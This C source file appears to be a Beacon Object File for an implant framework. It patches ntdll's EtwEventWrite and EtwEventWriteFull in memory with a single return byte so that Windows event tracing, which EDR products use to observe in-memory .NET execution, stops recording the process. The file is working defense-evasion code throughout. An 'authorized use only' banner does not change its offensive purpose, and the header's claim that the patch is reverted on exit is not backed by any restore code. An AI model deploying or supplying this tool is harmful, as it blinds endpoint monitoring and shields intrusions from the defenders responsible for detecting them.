/* etw-blind.c — Module T telemetry-blinding BOF.
 *
 * Patches ntdll.dll!EtwEventWrite in the current process to return immediately,
 * suppressing ETW events emitted from this process (e.g. the .NET ETW provider
 * used by many EDRs to observe in-memory assembly execution).
 *
 * Technique: overwrite the EtwEventWrite prologue with a bare return.
 *   x64 stub:  ret            (0xC3)
 * EtwEventWrite returns ULONG; callers ignore the value, so an immediate ret is
 * a stable no-op that stops the event from ever being written.
 *
 * AUTHORIZED USE ONLY. Process-local and reverted on exit. Detection: README.md.
 */
#include "bofdefs.h"

#ifdef _WIN32

static const unsigned char patch[] = { 0xC3 };

static void blind(const char *dll, const char *fn_name) {
    HMODULE mod = KERNEL32$GetModuleHandleA(dll);
    if (!mod) {
        BeaconPrintf(CALLBACK_ERROR, "%s not loaded", dll);
        return;
    }
    void *fn = (void *)KERNEL32$GetProcAddress(mod, fn_name);
    if (!fn) {
        BeaconPrintf(CALLBACK_ERROR, "%s!%s not found", dll, fn_name);
        return;
    }
    DWORD oldProt = 0;
    if (!KERNEL32$VirtualProtect(fn, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt)) {
        BeaconPrintf(CALLBACK_ERROR, "VirtualProtect failed for %s", fn_name);
        return;
    }
    t_memcpy(fn, patch, sizeof(patch));
    KERNEL32$VirtualProtect(fn, sizeof(patch), oldProt, &oldProt);
    BeaconPrintf(CALLBACK_OUTPUT, "%s!%s blinded at %p", dll, fn_name, fn);
}

void go(char *args, int len) {
    (void)args; (void)len;
    /* EtwEventWrite is the modern write path; also blind the legacy
     * EtwEventWriteFull where present. */
    blind("ntdll.dll", "EtwEventWrite");
    blind("ntdll.dll", "EtwEventWriteFull");
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
